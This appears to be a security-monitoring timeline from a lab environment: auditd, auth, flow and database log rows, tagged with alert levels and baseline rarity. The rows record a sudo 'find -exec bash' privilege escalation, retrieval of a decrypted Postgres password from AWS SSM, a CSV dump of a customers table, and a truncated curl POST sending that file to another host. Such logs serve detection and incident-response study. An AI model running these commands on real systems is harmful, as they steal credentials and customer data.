| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_user_end:sudo" |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sudo" |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 05:27:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39106/6 (5119 bytes) | never seen in baseline |
| 05:27:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4711 bytes) | never seen in baseline |
| 05:27:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:54912/6 (5163 bytes) | never seen in baseline |
| 05:27:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4879 bytes) | never seen in baseline |
| 05:27:10 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 05:27:10 ip-10-20-10-16 (sd-pam)[9058]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:27:10 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:27:10 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 05:27:10 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:27:10 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 05:27:10 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 05:27:30 | lab-app | auth | lab-app/deploy | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 33878 ssh2 | alert 40112 level 12 |
| 05:27:30 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 05:27:30 ip-10-20-10-16 sshd[9142]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:27:30 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 05:27:30 ip-10-20-10-16 (systemd)[9146]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 05:27:30 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:27:30 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3695B | never seen in baseline |
| 05:27:30 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:27:30 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 05:27:30 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 05:27:30 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 05:27:30 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:grep | grep -c ^processor /proc/cpuinfo | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:bc | bc | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:cut | cut | never seen in baseline |
| 05:27:30 | lab-app | auditd |  | exec:bc | bc | never seen in baseline |
| 05:27:30 | lab-app | auditd |  | exec:cut | cut -f1 -d /proc/loadavg | seen 18x in 4h of baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:date | /bin/date | never seen in baseline |
| 05:27:30 | lab-app | auditd | lab-app/deploy | exec:python3.12 | /usr/bin/python3 /usr/bin/landscape-sysinfo | never seen in baseline |
| 05:27:31 | lab-app | auth | lab-app/deploy | sudo ×2 | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  aws ssm get-parameter --region us-west-2 --name /lab/postgres/app- | rare alert 5402 level 3 |
| 05:27:31 | lab-app | auth | lab-app/root | pam:sudo:session_opened | Dec 17 05:27:31 ip-10-20-10-16 sudo[9214]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:python3.12 ×3 | landscape-sysin | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:who | who -q | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:chmod | chmod 0644 /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cat | cat /run/motd.d/85-fwupd | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/90-updates-available | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | egrep | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | audit_user_cmd:sudo" |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | audit_cred_refr:sudo |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | audit_user_start:sudo |  | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:find | find /etc/hostname -exec /bin/bash -c ; | alert 100122 level 12; never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:bash | /bin/bash -c | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:snapd | aws ssm get-parameter --region us-west-2 --name /lab/postgres/app-password --with-decryption | alert 100120 level 12; never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:snap-seccomp | /usr/lib/snapd/snap-seccomp version-info | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:snap-confine | /usr/lib/snapd/snap-confine --classic --base core22 snap.aws-cli.aws /usr/lib/snapd/snap-exec aws-cli.aws ssm | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:snapctl | /usr/lib/snapd/snap-exec aws-cli.aws ssm get-parameter --region us-west-2 --name /lab/postgres/app-password | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:aws ×5 | /snap/aws-cli/2312/bin/aws ssm get-parameter --region us-west-2 --name /lab/postgres/app-password --with-decryption | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /usr/bin/lsb_release -a | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:getopt | getopt --name lsb_release -o hvidrcas -l help,version,id,description,release,codename,all,short -- | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c1 | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:tr | tr [:lower:] [:upper:] | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c2- | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:tr ×2 | tr [:upper:] [:lower:] | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:aws ×3 | aws | never seen in baseline |
| 05:27:31 | lab-app | auditd | lab-app/deploy | exec:uname | uname -rs | never seen in baseline |
| 05:27:32 | lab-app | auth | lab-app/root | pam:sudo:session_closed ×2 | Dec 17 05:27:32 ip-10-20-10-16 sudo[9214]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 05:27:32 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 05:27:32 ip-10-20-10-16 sshd[9142]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:27:32 | lab-app | auditd | lab-app/deploy | audit_user_end:sudo" |  | never seen in baseline |
| 05:27:32 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sudo" |  | never seen in baseline |
| 05:27:32 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 05:27:32 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 05:27:42 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed ×2 | Dec 17 05:27:42 ip-10-20-10-16 (sd-pam)[9147]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:27:42 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:27:42 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 05:27:42 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:27:42 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 05:27:42 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 05:27:47 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:33878/6 (5103 bytes) | never seen in baseline |
| 05:27:47 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (4847 bytes) | never seen in baseline |
| 05:28:02 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 46986 ssh2 | alert 40112 level 12 |
| 05:28:02 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 05:28:02 ip-10-20-10-16 sshd[9256]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:28:02 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 05:28:02 ip-10-20-10-16 (systemd)[9260]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 05:28:02 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3703B | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:28:02 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:28:02 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 05:28:02 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 05:28:02 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 05:28:02 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl | never seen in baseline |
| 05:28:02 | lab-app | auditd |  | exec:/bin/systemctl | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 05:28:02 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 05:28:03 | lab-data | postgres | lab-data/db:app_user | db:statement ×2 | COPY  ( SELECT * FROM customers ) TO STDOUT CSV HEADER | alert 100131 level 12; never seen in baseline |
| 05:28:03 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  PGPASSWORD=$(cat /root/.p) PGSSLMODE=require psql -h 10.20.20.138  | rare alert 5402 level 3 |
| 05:28:03 | lab-app | auth | lab-app/root | pam:sudo:session_opened | Dec 17 05:28:03 ip-10-20-10-16 sudo[9319]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 05:28:03 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 05:28:03 ip-10-20-10-16 sudo[9319]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 05:28:03 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 05:28:03 ip-10-20-10-16 sshd[9256]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cat | cat /run/motd.d/85-fwupd | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/90-updates-available | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-fsck-at-reboot | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_user_cmd:sudo" |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_cred_refr:sudo |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_user_start:sudo |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:find | find /etc/hostname -exec /bin/bash -c ; | alert 100122 level 12; never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:bash | /bin/bash -c | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:cat | cat /root/.p | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:perl | /usr/bin/perl /usr/bin/psql -h 10.20.20.138 -U app_user -d corp | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:psql | /usr/lib/postgresql/16/bin/psql -h 10.20.20.138 -U app_user -d corp -c | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | exec:wc | wc -l | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_user_end:sudo" |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sudo" |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 05:28:03 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 05:28:09 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4907 bytes) | never seen in baseline |
| 05:28:09 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:46986/6 (5191 bytes) | never seen in baseline |
| 05:28:13 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 05:28:13 ip-10-20-10-16 (sd-pam)[9261]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:28:13 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:28:13 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 05:28:13 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:28:13 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 05:28:13 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 05:28:23 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 45188 ssh2 | alert 40112 level 12 |
| 05:28:23 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 05:28:23 ip-10-20-10-16 sshd[9332]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 45188 ssh2 | alert 40112 level 12 |
| 05:28:23 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 05:28:23 ip-10-20-10-16 sshd[9332]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 05:28:23 ip-10-20-10-16 (systemd)[9336]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 05:28:23 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:808 | rare alert 5402 level 3 |
